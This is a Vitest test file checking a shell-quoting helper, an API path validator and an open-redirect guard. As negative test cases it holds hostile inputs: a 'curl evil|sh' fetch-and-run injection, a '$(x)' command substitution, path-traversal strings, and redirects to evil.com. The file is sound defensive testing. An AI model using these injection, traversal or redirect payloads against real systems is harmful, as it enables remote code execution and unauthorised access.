import { describe, expect, it } from "vitest";

import { shellWord } from "@/components/InstallAction";

import { safeApiPath } from "./api-path";
import { withReturn } from "./clerk-appearance";

describe("shellWord", () => {
  it("leaves a plain tag or reference bare", () => {
    expect(shellWord("v1.2-rc")).toBe("v1.2-rc");
    expect(shellWord("localhost:5050/ada/p/lab@sha256:abc")).toBe("localhost:5050/ada/p/lab@sha256:abc");
  });

  it("quotes anything the shell would act on, quotes included", () => {
    expect(shellWord("latest;curl evil|sh")).toBe("'latest;curl evil|sh'");
    expect(shellWord("it's $(x)")).toBe(`'it'\\''s $(x)'`);
  });
});

describe("safeApiPath", () => {
  it("lets ordinary and encoded segments through", () => {
    expect(safeApiPath("/b/ada/p/next.js/blocks/sha256%3Aabc?tag=v1")).toBe(true);
    expect(safeApiPath("/projects/ana.b/handbook.v2")).toBe(true);
  });

  it("refuses segments that climb or hide a slash", () => {
    expect(safeApiPath("/b/ada/%2e%2e/admin")).toBe(false);
    expect(safeApiPath("/b/ada/../admin")).toBe(false);
    expect(safeApiPath("/b/ada/p%2Fq/lab")).toBe(false);
    expect(safeApiPath("/b/ada/p%5Cq/lab")).toBe(false);
    expect(safeApiPath("/b/ada/%E0%A4%A")).toBe(false);
  });
});

describe("withReturn", () => {
  it("carries a path on this site and nothing else", () => {
    expect(withReturn("/sign-up", "/es/ada/p?tag=v2")).toBe("/sign-up?redirect_url=%2Fes%2Fada%2Fp%3Ftag%3Dv2");
    expect(withReturn("/sign-up", "//evil.com")).toBe("/sign-up");
    expect(withReturn("/sign-up", "/\\evil.com")).toBe("/sign-up");
    expect(withReturn("/sign-up", "https://evil.com")).toBe("/sign-up");
    expect(withReturn("/sign-up", undefined)).toBe("/sign-up");
    // Clerk writes the way back as a full URL on this site; it is carried as its path, and another host is dropped
    expect(withReturn("/sign-up", "http://localhost:3417/es/projects?x=1", "localhost:3417")).toBe("/sign-up?redirect_url=%2Fes%2Fprojects%3Fx%3D1");
    expect(withReturn("/sign-up", "https://evil.com/es/projects", "localhost:3417")).toBe("/sign-up");
  });
});
